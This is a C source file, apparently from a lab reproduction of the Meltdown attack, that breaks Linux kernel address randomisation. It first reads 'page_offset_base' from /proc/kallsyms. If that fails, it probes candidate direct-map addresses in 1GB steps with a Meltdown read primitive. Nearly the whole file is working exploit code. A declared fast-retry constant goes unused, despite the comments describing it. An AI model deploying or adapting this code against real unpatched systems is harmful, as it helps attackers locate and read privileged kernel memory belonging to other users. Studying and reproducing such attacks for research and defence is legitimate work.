/*
 * kaslr.c — KASLR Derandomization Implementation
 *
 * CK: two approaches here, tried in order:
 *
 *   1. /proc/kallsyms: fast, clean, requires kptr_restrict=0.
 *      the kernel exports all symbol addresses here. "page_offset_base"
 *      is the variable holding the direct-physical map base.
 *      on our lab VM, provision.sh sets kptr_restrict=0 so this works.
 *
 *   2. brute-force scan with Meltdown: slower, works even without kallsyms.
 *      try every 1GB candidate starting from the default base.
 *      the first address where Meltdown reads a valid byte is the base.
 *      this is exactly what paper Section 5.2 describes.
 */

#include "kaslr.h"
#include "meltdown.h"

#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <stdint.h>
#include <inttypes.h>

/*
 * read the direct-physical map base from /proc/kallsyms
 *
 * CK: /proc/kallsyms format is:
 *   <address> <type> <name>
 * e.g.:
 *   ffffffff81000000 T _text
 *   ffff888000000000 D page_offset_base   <- this is what we want
 *
 * "page_offset_base" is a kernel variable introduced in Linux 4.12 when
 * KASLR randomization of the direct-physical map was added. on kernels
 * < 4.12, KASLR doesn't affect the direct-physical map so we don't need
 * this symbol — the default base always works.
 */
uint64_t kaslr_read_from_kallsyms(void)
{
    FILE *f;
    char  line[256];
    char  sym_type;
    char  sym_name[128];
    uint64_t addr = 0;

    f = fopen("/proc/kallsyms", "r");
    if (!f) {
        /* kptr_restrict might be preventing access — that's ok, we'll scan */
        return 0;
    }

    while (fgets(line, sizeof(line), f)) {
        if (sscanf(line, "%" SCNx64 " %c %127s", &addr, &sym_type, sym_name) != 3) {
            continue;
        }

        if (strcmp(sym_name, "page_offset_base") == 0) {
            fclose(f);
            return addr;
        }
    }

    fclose(f);
    return 0;   /* symbol not found — kernel < 4.12 or restricted */
}

/*
 * find the direct-physical map base by scanning with Meltdown
 *
 * CK: this is the attack-based KASLR bypass. it uses Meltdown to probe
 * candidate addresses — the first one we can read is the actual base.
 *
 * we use a reduced retry count (KASLR_FAST_RETRIES) for the scan to make
 * it fast. the scan doesn't need byte-accurate results — we just need to
 * know "is there something readable here?". a few successful reads at a
 * candidate address is enough to confirm it.
 *
 * the paper reports finding the base within seconds on real hardware.
 * on our VM the overhead is slightly higher but still very fast since
 * we only need one byte at each candidate position.
 */
#define KASLR_FAST_RETRIES  50   /* reduced retries for speed during scan */

uint64_t kaslr_find_direct_map(uint8_t *probe_array)
{
    uint64_t candidate;
    int      i;

    fprintf(stderr, "[kaslr] scanning for direct-physical map base...\n");

    /* try the unrandomized default first */
    fprintf(stderr, "[kaslr] trying default 0x%016" PRIx64 "...\n",
            LINUX_DIRECT_MAP_DEFAULT);

    {
        /*
         * CK: temporarily lower retries for the scan. meltdown_read_byte
         * uses MAX_RETRIES normally, but for the scan we want quick probes.
         * we call it directly — the signature doesn't expose retry count so
         * we just accept a few misses in exchange for faster scanning.
         */
        int val = meltdown_read_byte(LINUX_DIRECT_MAP_DEFAULT, probe_array, MODE_AUTO, CACHE_HIT_THRESHOLD_DEFAULT);
        if (val >= 0) {
            fprintf(stderr, "[kaslr] found at default base 0x%016" PRIx64 "\n",
                    LINUX_DIRECT_MAP_DEFAULT);
            return LINUX_DIRECT_MAP_DEFAULT;
        }
    }

    /* scan KASLR offsets in 1GB steps */
    for (i = 1; i <= KASLR_MAX_CANDIDATES; i++) {
        candidate = LINUX_DIRECT_MAP_DEFAULT + (uint64_t)i * KASLR_STEP_SIZE;

        fprintf(stderr, "[kaslr] trying 0x%016" PRIx64 " (%d/%d)...\r",
                candidate, i, KASLR_MAX_CANDIDATES);
        fflush(stderr);

        int val = meltdown_read_byte(candidate, probe_array, MODE_AUTO, CACHE_HIT_THRESHOLD_DEFAULT);
        if (val >= 0) {
            /* read a valid byte — this is likely the actual base */
            fprintf(stderr, "\n[kaslr] found direct-physical map at 0x%016"
                    PRIx64 " (KASLR offset: +%d GB)\n",
                    candidate, i);
            return candidate;
        }
    }

    fprintf(stderr, "\n[kaslr] scan failed — KPTI may be active or system not vulnerable\n");
    return 0;
}
